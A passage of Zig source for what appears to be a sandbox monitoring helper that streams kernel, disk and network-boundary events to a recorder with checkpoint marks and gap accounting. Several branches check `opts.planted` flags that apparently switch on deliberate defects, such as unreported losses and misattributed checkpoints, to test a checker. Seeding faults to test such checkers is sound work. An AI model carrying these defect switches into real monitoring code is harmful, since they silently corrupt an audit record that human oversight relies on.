        for ([_]ring_drain.Ring{ .proc, .file }) |ring| {
            const i = @backingInt(ring);
            const theirs = if (unmapped) 0 else blk: {
                const head = ring_drain.headWord(region, ring);
                const ahead: u32 = @as(u32, @truncate(head)) -% @as(u32, @truncate(read.cursor[i]));
                // Further on than the ring holds, it is the guest's own making.
                break :blk if (ahead <= read.nslots[i]) ahead + ((head >> 32) & ring_drain.drops_max) else 0;
            };
            l.streams[indexOf(.kernel_ring)].skip((read.unsaid[i] + theirs) -| l.kernel_told[i]);
            l.kernel_told[i] = 0;
        }
    }

    /// The moment of checkpoint `since`, for the kernel's stream: under the lock.
    fn kernelMoment(l: *Link, since: u64) void {
        if (l.moments_len == moments_max) {
            // The oldest is over, and which reports came before it is no longer known.
            if (!l.moments[0].in and !l.moments[0].due) l.markDue(0, true, null);
            if (!l.moments[0].in) l.moments[1].standsFor(&l.moments[0]);
            l.dropMoment();
        }
        const m = &l.moments[l.moments_len];
        m.* = .{ .id = since, .told_ns = l.momentNow() };
        l.moments_len += 1;
        const region = l.rings orelse {
            m.passed = true;
            return l.markFree();
        };
        // Seen once, for good: the guest may write there what it likes later.
        if (!l.rings_laid_out) l.rings_laid_out = ring_drain.laidOut(region);
        if (!l.rings_laid_out) {
            // Nothing was reported yet.
            m.passed = true;
            return l.markFree();
        }
        if (l.opts.planted.rings_looked_at_late) m.unread = true else lookAtRings(m, region);
        if (l.opts.planted.mark_waits_for_none) l.markFree();
    }

    /// The newest moment waits for no report.
    fn markFree(l: *Link) void {
        l.markDue(l.moments_len - 1, false, null);
        l.kernelMarks();
    }

    /// Where the rings stand, for `m`. The file ring's first: a process is reported before what it
    /// does, so none of its acts is then before `m` with the process after it.
    fn lookAtRings(m: *Moment, region: ring_drain.Region) void {
        for ([_]ring_drain.Ring{ .file, .proc }) |ring| {
            const head = ring_drain.headWord(region, ring);
            const i = @backingInt(ring);
            m.at[i] = @truncate(head);
            m.drops[i] = @intCast((head >> 32) & ring_drain.drops_max);
        }
        m.unread = false;
    }

    /// The awake time, or the last one read when the clock cannot be read: under the lock.
    fn momentNow(l: *Link) u64 {
        if (sys.tryAwakeNs()) |t| {
            l.moment_ns = @max(l.moment_ns, t);
        } else |err| switch (err) {
            error.ClockFailed => {},
        }
        return l.moment_ns;
    }

    /// How far the rings are read: by ring, the next place to read, the losses before it that no
    /// record handed on said, and the records the ring holds.
    pub const RingsRead = struct {
        cursor: [ring_drain.rings]u64,
        unsaid: [ring_drain.rings]u64,
        nslots: [ring_drain.rings]u64,

        pub fn of(reader: *const ring_drain.Reader) RingsRead {
            return .{ .cursor = reader.cursor, .unsaid = .{ reader.unsaid(0), reader.unsaid(1) }, .nslots = reader.layout.nslots };
        }
    };

    /// The rings were read, up to `read`, or could not be: puts in the mark of each moment whose
    /// reports were all read. Called each time the rings are looked at, also when nothing was there.
    pub fn ringsRead(l: *Link, read: ?RingsRead) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            if (read) |r| l.rings_read = r;
            if (l.moments_len == 0) return;
            const now_ns = l.momentNow();
            for (l.moments[0..l.moments_len]) |*m| {
                if (m.unread) if (l.rings) |region| lookAtRings(m, region);
                if (read) |*r| pass(m, r);
            }
            for (l.moments[0..l.moments_len], 0..) |*m, i| {
                if (m.in or m.due) continue;
                const waited = now_ns -| m.told_ns >= @as(u64, l.opts.moment_wait_ms) * std.time.ns_per_ms;
                if (!m.passed and !waited) break;
                l.markDue(i, !m.passed, if (read) |*r| r else null);
            }
            l.kernelMarks();
        }
        l.notify();
    }

    /// Whether the rings are read past `m`. A head further on than its ring holds is the guest's own
    /// making, and nothing of it is waited for: a real one is within the ring's size of the reader's
    /// place at the moment, which has only moved on since.
    fn pass(m: *Moment, r: *const RingsRead) void {
        var all = true;
        for (&m.at, &m.drops, r.cursor, r.nslots) |*at, *drops, cursor, nslots| {
            const ahead = at.* -% @as(u32, @truncate(cursor));
            if (!m.checked and ahead < 1 << 31 and ahead > nslots) {
                at.* = @truncate(cursor);
                drops.* = 0;
            }
            all = all and Moment.reached(at.*, cursor);
        }
        m.checked = true;
        m.passed = m.passed or all;
    }

    /// Says what was lost before `m`, whose reports are read, and no record said yet: a gap before
    /// its mark. Under the lock.
    fn sayDrops(l: *Link, m: *Moment, r: *const RingsRead) void {
        if (l.opts.planted.drops_after_the_mark) return;
        for (m.at, m.drops, r.cursor, r.unsaid, &l.kernel_told) |at, drops, cursor, unsaid, *told| {
            // The kernel's drops at the moment are of its next record, unless one was read since.
            const none_since = @as(u32, @truncate(cursor)) == at;
            const gone = unsaid + if (none_since) drops else 0;
            if (gone <= told.*) continue;
            // Of the slots passed over, some may be past the moment.
            if (!none_since) m.late = true;
            l.streams[indexOf(.kernel_ring)].skip(gone - told.*);
            told.* = gone;
        }
    }

    /// The mark of moment `i` waits no longer: what is known lost before it is said, or, `forced`,
    /// that reports from before it did not come, and it goes in once there is room. A mark before it
    /// that has none has nothing left to end. Under the lock.
    fn markDue(l: *Link, i: usize, forced: bool, read: ?*const RingsRead) void {
        const m = &l.moments[i];
        if (i > 0 and !l.moments[i - 1].in and !l.opts.planted.marks_each_put_in) m.standsFor(&l.moments[i - 1]);
        if (forced) {
            l.streams[indexOf(.kernel_ring)].skip(1);
            m.late = true;
        } else if (read) |r| l.sayDrops(m, r);
        m.due = true;
        l.putOwed(m);
    }

    fn putOwed(l: *Link, m: *Moment) void {
        if (!l.putMark(.kernel_ring, m.id, m.late, !m.passed)) {
            m.late = true;
            return;
        }
        m.in = true;
        if (l.kernel_unread) l.streams[indexOf(.kernel_ring)].skip(1);
    }

    /// Puts in the mark there was no room for, and lets go of the moments that are over: under the
    /// lock.
    fn kernelMarks(l: *Link) void {
        for (l.moments[0..l.moments_len]) |*m| if (m.due and !m.in) l.putOwed(m);
        while (l.moments_len > 0) {
            const m = &l.moments[0];
            const over = m.passed or l.opts.planted.forced_mark_ends_moment or l.opts.planted.mark_waits_for_none;
            if (!m.in or !over) break;
            l.dropMoment();
        }
    }

    /// Lets go of the oldest moment.
    fn dropMoment(l: *Link) void {
        l.kernel_base = l.moments[0].id;
        l.kernel_base_known = l.moments[0].passed or l.opts.planted.forced_mark_ends_moment;
        l.moments_len -= 1;
        std.mem.copyForwards(Moment, l.moments[0..l.moments_len], l.moments[1..][0..l.moments_len]);
    }

    /// No observer reads this disk, which the disk tap said once: from now on a gap says it again
    /// after each mark.
    pub fn diskUnread(l: *Link) void {
        l.mutex.lock();
        defer l.mutex.unlock();
        l.disk_unread = true;
    }

    /// Nothing reads the kernel's reports in this run: one is said missing now, and again after each
    /// mark.
    pub fn kernelUnread(l: *Link) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.kernel_unread = true;
            l.mark(.kernel_ring);
            l.streams[indexOf(.kernel_ring)].skip(1);
        }
        l.notify();
    }

    /// A gap of the disk tap's that the helper found itself: under the lock.
    fn ownGap(l: *Link, comptime reason: []const u8) void {
        const fields = "{\"reason\":\"" ++ reason ++ "\",\"block\":0,\"commit\":0,\"ino\":0}";
        @memcpy(l.fields_buf[0..fields.len], fields);
        l.streams[indexOf(.disk_tap)].putAs("disk_gap", l.withSince(l.fields_buf[0..fields.len], l.disk_at), .kept);
    }

    /// Where a line's fields are made: `withSince` has room after them.
    fn lineBuf(l: *Link) []u8 {
        return l.fields_buf[0 .. l.fields_buf.len - since_max];
    }

    /// `fields`, an object at the start of `lineBuf`, with the checkpoint `since` that what it says
    /// came after, last.
    fn withSince(l: *Link, fields: []const u8, since: ?u64) []const u8 {
        const id = since orelse return fields;
        const after = if (fields.len > "{}".len) "," else "";
        const more = std.fmt.bufPrint(l.fields_buf[fields.len - 1 ..], "{s}\"since\":{d}}}", .{ after, id }) catch |err| switch (err) {
            // `kept_line_max` holds any: a line that named none would be put by its number.
            error.NoSpaceLeft => return fields,
        };
        return l.fields_buf[0 .. fields.len - 1 + more.len];
    }

    /// What the record calls the line at `place` of source `s` now (`Numbered.lineAt`).
    pub fn lineOf(l: *Link, s: Stream, place: u64) ?Numbered.Line {
        l.mutex.lock();
        defer l.mutex.unlock();
        return l.streams[indexOf(s)].lineAt(place);
    }

    pub fn diskLine(l: *Link, place: u64) ?Numbered.Line {
        return l.lineOf(.disk_tap, place);
    }

    /// One event of the journal's observer; `obs` names a fact's paths. Returns the place of the
    /// line the event takes among all the disk tap's, or, for a commit, which takes none, the next
    /// one's: its number too, until a count is lost (`diskLine`).
    pub fn diskEvent(l: *Link, ev: observer.Event, obs: ?*observer.Observer) u64 {
        const line = blk: {
            l.mutex.lock();
            defer l.mutex.unlock();
            const s = &l.streams[indexOf(.disk_tap)];
            // The mark first: it takes a place of its own.
            l.mark(.disk_tap);
            const n = s.nextPlace();
            switch (ev) {
                .fact => |f| {
                    const fields = fileChange(l.lineBuf(), f.commit, &f.fact, f.checksum_unchecked, obs) orelse {
                        s.skip(1);
                        break :blk 0;
                    };
                    s.put("file_change", l.withSince(fields, l.disk_at));
                },
                .gap => |g| switch (g.reason) {
                    // Numbers taken with no line: the recorder writes a gap of as many.
                    .left_out => s.skip(g.events),
                    else => {
                        const fields = diskGap(l.lineBuf(), g) orelse {
                            s.skip(1);
                            break :blk 0;
                        };
                        s.putAs("disk_gap", l.withSince(fields, l.disk_at), .kept);
                    },
                },
                // A commit applied changes no line of its own.
                .commit => return n,
            }
            break :blk s.keptAt(n);
        };
        l.notify();
        return line;
    }

    /// Records a storage fault pause as a `disk_gap` fact so the immutable record shows why the
    /// helper paused the computer (`B20f`).
    pub fn storageFault(l: *Link) void {
        l.sayOwnGap("paused_by_fault");
    }

    /// Records that the computer's power was cut before it had shut down: what its guest had not
    /// written to its disk by then is lost, and no other line says so.
    pub fn powerCut(l: *Link) void {
        l.sayOwnGap("power_cut");
    }

    fn sayOwnGap(l: *Link, comptime reason: []const u8) void {
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.mark(.disk_tap);
            l.ownGap(reason);
        }
        l.notify();
    }

    /// What reads each record of the report rings before the matcher hears it.
    pub fn kernelTap(l: *Link) ring_drain.Sink {
        return .{ .ctx = l, .record = onKernelRecord };
    }

    /// Where the line of each record of the rings is.
    pub fn kernelLines(l: *Link) ring_matcher.LinesAt {
        return .{ .ctx = l, .line = lastKernelLine };
    }

    fn lastKernelLine(ctx: *anyopaque) u64 {
        const l: *Link = @ptrCast(@alignCast(ctx));
        l.mutex.lock();
        defer l.mutex.unlock();
        return l.kernel_line;
    }

    fn onKernelRecord(ctx: *anyopaque, r: *const ring_drain.Record) void {
        const l: *Link = @ptrCast(@alignCast(ctx));
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.kernelRecord(r);
        }
        l.notify();
    }

    fn kernelRecord(l: *Link, r: *const ring_drain.Record) void {
        const s = &l.streams[indexOf(.kernel_ring)];
        const ring: usize = @backingInt(r.ring);
        l.kernel_line = 0;
        l.mark(.kernel_ring);
        // The newest checkpoint whose moment is before its place in its ring, whenever it is read.
        var since = l.kernel_base;
        var known = l.kernel_base_known;
        for (l.moments[0..l.moments_len], 0..) |*m, i| {
            if (m.unread) if (l.rings) |region| lookAtRings(m, region);
            if (!m.passed and !m.before(ring, r.seq)) break;
            since = m.id;
            known = true;
            if (m.in) continue;
            m.late = true;
            if (i > 0 and !l.moments[i - 1].in and !l.opts.planted.marks_each_put_in) m.standsFor(&l.moments[i - 1]);
        }
        if (l.opts.planted.report_named_when_read) since = l.disk_at;
        // The records the kernel dropped, or the reader passed over, just before this one, less those
        // a mark's gap said.
        const told = l.kernel_told[ring];
        l.kernel_told[ring] = 0;
        s.skip((@as(u64, r.gap_before) + @intFromBool(r.gap_more) + r.passed_over_before) -| told);
        // A record reserved before a restore or a fork belongs to the count before it.
        if (r.stale or kernelKind(r) == null) return;
        // No line says something of a wrong checkpoint: the record says one is missing.
        if (!known) return s.skip(1);
        // Its fields may not fit a line: the same.
        const m = kernelLine(l.lineBuf(), r) orelse return s.skip(1);
        // A process's life keeps room a flood of file and network reports cannot take.
        const class: Numbered.Class = switch (r.ring) {
            .proc => .kept,
            .file => .ordinary,
        };
        const place = s.nextPlace();
        s.putAs(m.kind, l.withSince(m.fields, since), class);
        l.kernel_line = s.keptAt(place);
    }

    // --- The link's thread.

    /// The awake time; the last one read when the clock cannot be read.
    fn now(l: *Link) u64 {
        if (sys.tryAwakeNs()) |t| {
            l.last_ns = t;
        } else |err| switch (err) {
            error.ClockFailed => {},
        }
        return l.last_ns;
    }

    fn loop(l: *Link) void {
        while (!l.stopping.load(.acquire)) {
            l.wake_armed.store(false, .release);
            const t = l.now();
            if (l.fd < 0 and t >= l.next_try_ns) l.connect(t);
            l.pump(t, false);
            l.wait(l.waitMs(t));
        }
        l.finish();
    }

    /// The time to wait: until the earliest heartbeat is due, the next try of the recorder, or
    /// `-1` when nothing is timed.
    fn waitMs(l: *Link, t: u64) i32 {
        if (l.fd < 0) return @intCast(@min((l.next_try_ns -| t) / std.time.ns_per_ms + 1, std.math.maxInt(i32)));
        // The socket is full: a heartbeat due could not leave either, and `wait` ends once there
        // is room.
        if (l.out.pos < l.out.len) return -1;
        const hb_ns = @as(u64, l.opts.heartbeat_ms) * std.time.ns_per_ms;
        var earliest: ?u64 = null;
        l.mutex.lock();
        defer l.mutex.unlock();
        for (&l.streams) |*s| {
            if (s.ended or !s.welcomed or s.count == null) continue;
            const due = s.last_frame_ns + hb_ns;
            earliest = if (earliest) |e| @min(e, due) else due;
        }
        const due = earliest orelse return -1;
        return @intCast(@min((due -| t) / std.time.ns_per_ms + 1, std.math.maxInt(i32)));
    }

    fn wait(l: *Link, ms: i32) void {
        var fds = [_]socket.PollFd{
            .{ .fd = l.wake.read_fd, .events = socket.poll_in, .revents = 0 },
            .{ .fd = l.fd, .events = socket.poll_in, .revents = 0 },
        };
        const n: usize = if (l.fd >= 0) 2 else 1;
        if (l.fd >= 0 and l.out.len > l.out.pos) fds[1].events |= socket.poll_out;
        _ = socket.pollMany(fds[0..n], ms) catch |err| switch (err) {
            error.PollFailed => sys.sleepMs(10),
        };
        if (fds[0].revents != 0) l.wake.drain();
        if (n == 2 and fds[1].revents != 0) l.readReplies();
    }

    fn connect(l: *Link, t: u64) void {
        l.next_try_ns = t + @as(u64, l.opts.retry_ms) * std.time.ns_per_ms;
        const fd = socket.connect(l.path()) catch |err| switch (err) {
            // No recorder there yet: tried again later.
            error.EngineUnreachable, error.SocketPathTooLong => return,
        };
        // The recorder is the engine of this user, as the kernel knows it.
        if (!socket.peerIs(fd, sys.geteuid())) {
            sys.close(fd);
            return;
        }
        socket.setNonBlocking(fd) catch |err| switch (err) {
            error.NonBlockingFailed => {
                sys.close(fd);
                return;
            },
        };
        l.fd = fd;
        l.connects += 1;
        l.out.len = 0;
        l.out.pos = 0;
        l.in_len = 0;
        l.owed();
    }

    /// A new link: each source says hello on it before anything else.
    fn owed(l: *Link) void {
        l.mutex.lock();
        defer l.mutex.unlock();
        for (&l.streams) |*s| {
            s.welcomed = false;
            s.hello_owed = !s.ended;
            // An end the recorder did not say it took is owed again.
            s.end_sent = false;
        }
    }

    fn disconnect(l: *Link) void {
        if (l.fd >= 0) sys.close(l.fd);
        l.fd = -1;
        l.out.len = 0;
        l.out.pos = 0;
        l.in_len = 0;
        l.mutex.lock();
        defer l.mutex.unlock();
        for (&l.streams) |*s| s.welcomed = false;
    }

    /// Puts into the link what each source owes, and sends what the socket takes now.
    /// `ending`: each source welcomed with nothing left to send ends its count.
    fn pump(l: *Link, t: u64, ending: bool) void {
        if (l.fd < 0) return;
        {
            l.mutex.lock();
            defer l.mutex.unlock();
            l.out.compact();
            for (&l.streams, 0..) |*s, i| l.fill(s, streamAt(i), t, ending);
        }
        while (l.out.pos < l.out.len) {
            const n = socket.sendSome(l.fd, l.out.buf[l.out.pos..l.out.len]) catch |err| switch (err) {
                error.SendFailed => {
                    l.lost();
                    return;
                },
            };
            if (n == 0) return;
            l.out.pos += n;
        }
    }

    fn version(l: *const Link) u32 {
        return if (l.opts.moments) moments_version else source_version;
    }

    fn fill(l: *Link, s: *Numbered, which: Stream, t: u64, ending: bool) void {
        if (s.ended) return;
        // A mark that found no room goes in once the recorder took lines.
        l.mark(which);
        // A source that never had a count and has no line has nothing to end.
        if (ending and s.count == null and s.next_n == 1) return;
        if (s.hello_owed) {
            if (l.out.room() < envelope_size + 21) return;
            l.out.envelope(l.computer, which, 21);
            l.out.int(u8, 1);
            l.out.int(u64, l.process);
            l.out.int(u32, l.version());
            l.out.int(u64, s.count orelse 0);
            s.hello_owed = false;
            s.last_frame_ns = t;
            return;
        }
        if (!s.welcomed) return;
        const count = s.count orelse return;
        if (s.firstUnsent()) |first| {
            var i = first;
            while (i < s.len) : (i += 1) {
                const e = s.at(i);
                const b = s.body(e);
                const frame_len = 1 + 8 + 8 + b.len;
                if (l.out.room() < envelope_size + frame_len) return;
                l.out.envelope(l.computer, which, frame_len);
                l.out.int(u8, 2);
                l.out.int(u64, count);
                l.out.int(u64, e.n);
                l.out.bytes(b);
                s.sent = e.n;
                s.unsent_at = i + 1;
                s.last_frame_ns = t;
            }
        }
        // Every line kept is sent: the numbers after the last one sent were dropped, and the
        // last number tells the recorder so.
        const last = s.next_n - 1;
        if (ending) {
            if (s.end_sent or l.out.room() < envelope_size + 17) return;
            l.out.envelope(l.computer, which, 17);
            l.out.int(u8, 4);
            l.out.int(u64, count);
            l.out.int(u64, last);
            s.sent = last;
            s.end_sent = true;
            s.end_of = count;
            s.last_frame_ns = t;
            return;
        }
        const due = t -| s.last_frame_ns >= @as(u64, l.opts.heartbeat_ms) * std.time.ns_per_ms;
        if ((last > s.sent or due) and l.out.room() >= envelope_size + 17) {
            l.out.envelope(l.computer, which, 17);
            l.out.int(u8, 3);
            l.out.int(u64, count);
            l.out.int(u64, last);
            s.sent = last;
            s.last_frame_ns = t;
        }
    }

    fn readReplies(l: *Link) void {
        while (l.fd >= 0) {
            const got = socket.recvSome(l.fd, l.in_buf[l.in_len..]) catch |err| switch (err) {
                error.RecvFailed => return l.lost(),
            };
            const n = got orelse return;
            if (n == 0) return l.lost();
            l.in_len += n;
            if (l.in_len < reply_size) continue;
            l.in_len = 0;
            const r = decodeReply(&l.in_buf, l.computer) orelse return l.lost();
            l.replies += 1;
            l.mutex.lock();
            defer l.mutex.unlock();
            l.streams[indexOf(r.stream)].answer(r, l.process);
        }
    }

    /// The recorder went away: tried again after `retry_ms`.
    fn lost(l: *Link) void {
        l.disconnect();
        l.next_try_ns = l.now() + @as(u64, l.opts.retry_ms) * std.time.ns_per_ms;
    }

    /// The stop: every count the recorder welcomed ends with its final number, once its lines
    /// are sent, and its end is waited for until `end_wait_ms` runs out.
    fn finish(l: *Link) void {
        const until = l.now() + @as(u64, l.opts.end_wait_ms) * std.time.ns_per_ms;
        while (true) {
            const t = l.now();
            if (t >= until) return;
            if (l.fd < 0) {
                // Nothing to end on a link that never was.
                if (l.connects == 0) return;
                l.connect(t);
                if (l.fd < 0) {
                    // The recorder is gone, and may be back before the time is up, as when the engine
                    // starts again. One that is not ends those counts with a gap of unknown size, as
                    // of a source that died.
                    sys.sleepMs(@intCast(@min(finish_retry_ms, (until - t) / std.time.ns_per_ms + 1)));
                    continue;
                }
            }
            l.pump(t, true);
            if (l.allEnded()) return;
            l.wait(@intCast(@max(1, (until -| t) / std.time.ns_per_ms)));
        }
    }

    /// How long a stop waits before it tries a recorder that is gone again.
    const finish_retry_ms = 50;

    fn allEnded(l: *Link) bool {
        l.mutex.lock();
        defer l.mutex.unlock();
        for (&l.streams) |*s| {
            // A source that never had a count and has no line has nothing to end.
            if (s.count == null and s.next_n == 1) continue;
            if (!s.ended) return false;
        }
        return true;
    }
};

/// What `boundary.record.Record` calls with each line it writes.
pub const LineHook = @import("boundary").record.LineHook;

// ---------------------------------------------------------------------------------------------
// Lines of the boundary
// ---------------------------------------------------------------------------------------------

pub const Mapped = struct {
    kind: []const u8,
    fields: []const u8,
    is_report: bool = false,
    /// Non-null when this line is an established boundary connection fact for `Matcher.connection` (`B15`).
    connection: ?types.Connection = null,
    /// Whether the line keeps room of its own (`boundaryClass`).
    class: Numbered.Class = .ordinary,
};

/// The boundary's lines that keep room of their own: its decisions on connections, the model
/// traffic it read, and each request it routed to a reading map, which names the call's format
/// for the panels that read only that format.
fn boundaryClass(kind: []const u8, o: *const std.json.ObjectMap) Numbered.Class {
    for ([_][]const u8{ "host_reached", "model_call", "tool_call" }) |k| {
        if (std.mem.eql(u8, k, kind)) return .kept;
    }
    if (std.mem.eql(u8, kind, "request")) {
        if (strOf(o.get("format"))) |format| if (format.len > 0) return .kept;
    }
    return .ordinary;
}

/// The fields every line of the record carries, which a source's line never names, the boundary's
/// own time and computer, which the record's line carries in its own way, and the checkpoint each
/// line came after, which the link alone says.
const dropped_fields = [_][]const u8{ "v", "seq", "prev", "time", "computer", "source", "is", "kind", "count", "t", "since" };

fn droppedField(name: []const u8) bool {
    for (dropped_fields) |d| if (std.mem.eql(u8, d, name)) return true;
    return false;
}

/// The boundary's line `text`, one JSON object as `boundary.record.Record` writes it, as a line
/// of the record: its kind, in `kind_buf`, and its fields, in `out`. Null when it does not read.
///
/// - `connection` is `host_reached`, its `way` as the boundary gives it (`passed`, `ended` once
///   both encrypted sides are ended at the boundary, `refused`), its bytes `bytes_out` and
///   `bytes_in`; a refused one is `denied`;
/// - `closed` is `host_reached` with `way` `closed`, the bytes the connection moved in all;
/// - `model` is `tool_call` for a fact about a tool (`tool_use`, `tool_input`, `tool_result`),
///   `model_call` otherwise;
/// - any other kind keeps its name, `-` written `_`.
pub fn boundaryLine(scratch: []u8, out: []u8, kind_buf: *[64]u8, text: []const u8) ?Mapped {
    var fba: std.heap.FixedBufferAllocator = .init(scratch);
    const v = std.json.parseFromSliceLeaky(std.json.Value, fba.allocator(), std.mem.trimEnd(u8, text, "\n"), .{}) catch return null;
    const o = switch (v) {
        .object => |o| o,
        .null, .bool, .integer, .float, .number_string, .string, .array => return null,
    };
    const raw_kind = switch (o.get("kind") orelse return null) {
        .string => |s| s,
        .null, .bool, .integer, .float, .number_string, .array, .object => return null,
    };
    const way = strOf(o.get("way"));
    var kind: []const u8 = undefined;
    var set_way: ?[]const u8 = null;
    var denied = false;
    var is_report = false;
    if (std.mem.eql(u8, raw_kind, "connection")) {
        kind = "host_reached";
        if (way) |w| denied = std.mem.eql(u8, w, "refused");
    } else if (std.mem.eql(u8, raw_kind, "closed")) {
        kind = "host_reached";
        set_way = "closed";
    } else if (std.mem.eql(u8, raw_kind, "model")) {
        const fact = strOf(o.get("fact")) orelse "";
        if (std.mem.startsWith(u8, fact, "program.")) {
            // Unverified request accounts reported by the program inside (`report-never-stored-as-fact`, B6).
            is_report = true;
            kind = "program_account";
        } else {
            const tool = std.mem.startsWith(u8, fact, "tool_call") or std.mem.startsWith(u8, fact, "tool_use") or std.mem.startsWith(u8, fact, "tool_input") or std.mem.startsWith(u8, fact, "tool_result");
            kind = if (tool) "tool_call" else "model_call";
        }
    } else {
        if (raw_kind.len == 0 or raw_kind.len > kind_buf.len) return null;
        for (raw_kind, 0..) |ch, i| kind_buf[i] = if (ch == '-') '_' else ch;
        kind = kind_buf[0..raw_kind.len];
    }
    if (!kindReads(kind)) return null;
    var w: std.Io.Writer = .fixed(out);
    var jw: std.json.Stringify = .{ .writer = &w };
    writeBoundaryFields(&jw, &o, set_way, denied) catch return null;
    return .{
        .kind = kind,
        .fields = w.buffered(),
        .is_report = is_report,
        .connection = if (!is_report and std.mem.eql(u8, raw_kind, "connection")) parseBoundaryConnection(o) else null,
        .class = boundaryClass(kind, &o),
    };
}

/// Parses a boundary `"kind":"connection"` JSON object into a matcher `types.Connection` fact (`B15`).
/// Refused attempts carry no established upstream address and return null.
fn parseBoundaryConnection(o: std.json.ObjectMap) ?types.Connection {
    if (o.get("way")) |way_v| switch (way_v) {
        .string => |s| if (std.mem.eql(u8, s, "refused") or std.mem.eql(u8, s, "closed")) return null,
        else => {},
    };
    const id_v = o.get("id") orelse return null;
    const boundary_n: u64 = switch (id_v) {
        .integer => |n| if (n > 0) @intCast(n) else return null,
        else => return null,
    };
    // The computer's own packet names the address it asked for: `address` is the one reached, which
    // is another when Ravine answered the lookup with a placeholder.
    const addr_v = o.get("asked") orelse o.get("address") orelse return null;
    const addr = switch (addr_v) {
        .string => |s| s,
        else => return null,
    };
    const parsed = parseHostPort(addr) orelse return null;
    const proto: types.Proto = if (o.get("proto")) |pv| switch (pv) {
        .string => |s| if (std.ascii.eqlIgnoreCase(s, "udp")) .udp else .tcp,
        else => .tcp,
    } else .tcp;
    const sport: ?u16 = if (o.get("sport")) |sv| switch (sv) {
        .integer => |n| std.math.cast(u16, n),
        else => null,
    } else null;
    const isn: ?u32 = if (o.get("isn")) |iv| switch (iv) {
        .integer => |n| std.math.cast(u32, n),
        else => null,
    } else null;
    return .{
        .proto = proto,
        .flow = .{ .dst = parsed.ip, .dport = parsed.port, .sport = sport },
        .isn = isn,
        .boundary_n = boundary_n,
    };
}

fn parseHostPort(addr: []const u8) ?struct { ip: u128, port: u16 } {
    if (addr.len == 0) return null;
    if (addr[0] == '[') {
        const close = std.mem.indexOfScalar(u8, addr, ']') orelse return null;
        if (close + 2 > addr.len or addr[close + 1] != ':') return null;
        const port = std.fmt.parseInt(u16, addr[close + 2 ..], 10) catch |err| switch (err) {
            error.Overflow, error.InvalidCharacter => return null,
        };
        const ip = parseIpv6ToU128(addr[1..close]) orelse return null;
        return .{ .ip = ip, .port = port };
    }
    const colon = std.mem.lastIndexOfScalar(u8, addr, ':') orelse return null;
    const port = std.fmt.parseInt(u16, addr[colon + 1 ..], 10) catch |err| switch (err) {
        error.Overflow, error.InvalidCharacter => return null,
    };
    const host = addr[0..colon];
    var parts = std.mem.splitScalar(u8, host, '.');
    var octets: [4]u8 = undefined;
    var count: usize = 0;
    while (parts.next()) |p| {
        if (count == 4) return null;
        octets[count] = std.fmt.parseInt(u8, p, 10) catch |err| switch (err) {
            error.Overflow, error.InvalidCharacter => return null,
        };
        count += 1;
    }
    if (count != 4) return null;
    const v4 = std.mem.readInt(u32, &octets, .big);
    return .{ .ip = (@as(u128, 0xffff) << 32) | @as(u128, v4), .port = port };
}

fn parseIpv6ToU128(text: []const u8) ?u128 {
    if (text.len < 2 or text.len > 39) return null;
    var head: [8]u16 = undefined;
    var tail: [8]u16 = undefined;
    var head_len: usize = 0;
    var tail_len: usize = 0;
    if (std.mem.indexOf(u8, text, "::")) |at| {
        if (std.mem.indexOf(u8, text[at + 1 ..], "::") != null) return null;
        head_len = readV6Groups(text[0..at], &head) orelse return null;
        tail_len = readV6Groups(text[at + 2 ..], &tail) orelse return null;
        if (head_len + tail_len > 7) return null;
    } else {
        head_len = readV6Groups(text, &head) orelse return null;
        if (head_len != 8) return null;
    }
    var groups: [8]u16 = @splat(0);
    @memcpy(groups[0..head_len], head[0..head_len]);
    @memcpy(groups[8 - tail_len ..], tail[0..tail_len]);
    var out: u128 = 0;
    for (groups) |g| out = (out << 16) | g;
    return out;
}

fn readV6Groups(text: []const u8, out: *[8]u16) ?usize {
    if (text.len == 0) return 0;
    var count: usize = 0;
    var parts = std.mem.splitScalar(u8, text, ':');
    while (parts.next()) |part| {
        if (count == 8 or part.len == 0 or part.len > 4) return null;
        out[count] = std.fmt.parseInt(u16, part, 16) catch |err| switch (err) {
            error.Overflow, error.InvalidCharacter => return null,
        };
        count += 1;
    }
    return count;
}

fn writeBoundaryFields(jw: *std.json.Stringify, o: *const std.json.ObjectMap, set_way: ?[]const u8, denied: bool) std.Io.Writer.Error!void {
    try jw.beginObject();
    var it = o.iterator();
    while (it.next()) |kv| {
        const name = kv.key_ptr.*;
        if (droppedField(name)) continue;
        if (std.mem.eql(u8, name, "way") and set_way != null) continue;
        const out_name = if (std.mem.eql(u8, name, "sent")) "bytes_out" else if (std.mem.eql(u8, name, "received")) "bytes_in" else name;
        try jw.objectField(out_name);
        try jw.write(kv.value_ptr.*);
    }
    if (set_way) |sw| {
        try jw.objectField("way");
        try jw.write(sw);
    }
    if (denied) {
        try jw.objectField("denied");
        try jw.write(true);
    }
    try jw.endObject();
}

fn strOf(v: ?std.json.Value) ?[]const u8 {
    return switch (v orelse return null) {
        .string => |s| s,
        .null, .bool, .integer, .float, .number_string, .array, .object => null,
    };
}

/// Whether the recorder takes `kind` from a source: lower-case letters, digits and `_`, a letter
/// first, and none of the kinds it writes itself.
pub fn kindReads(kind: []const u8) bool {
    if (kind.len == 0 or kind.len > 64) return false;
    if (!std.ascii.isLower(kind[0])) return false;
    for (kind) |ch| if (!(std.ascii.isLower(ch) or std.ascii.isDigit(ch) or ch == '_')) return false;
    for ([_][]const u8{ "mark", "gap", "silence" }) |k| if (std.mem.eql(u8, k, kind)) return false;
    return true;
}

// ---------------------------------------------------------------------------------------------
// Lines of the disk tap
// ---------------------------------------------------------------------------------------------

/// A path of the computer's disk, as the observer names it, in `buf`: the entry's directory and
/// name when the fact names one, else the inode's own path.
fn entryPath(buf: *[observer.path_max]u8, out: []u8, obs: ?*observer.Observer, entry: ?types.Entry, ino: ?u64) ?[]const u8 {
    const o = obs orelse return null;
    if (entry) |e| return pathIn(buf, out, o, std.math.cast(u32, e.parent) orelse return null, e.name.slice());
    const i = std.math.cast(u32, ino orelse return null) orelse return null;
    const p = o.path(i, buf);
    if (p.len > out.len) return null;
    @memcpy(out[0..p.len], p);
    return out[0..p.len];
}

/// The path of name `name` of directory `parent`.
fn pathIn(buf: *[observer.path_max]u8, out: []u8, o: *observer.Observer, parent: u32, name: []const u8) ?[]const u8 {
    const dir = o.path(parent, buf);
    const sep: []const u8 = if (std.mem.endsWith(u8, dir, "/")) "" else "/";
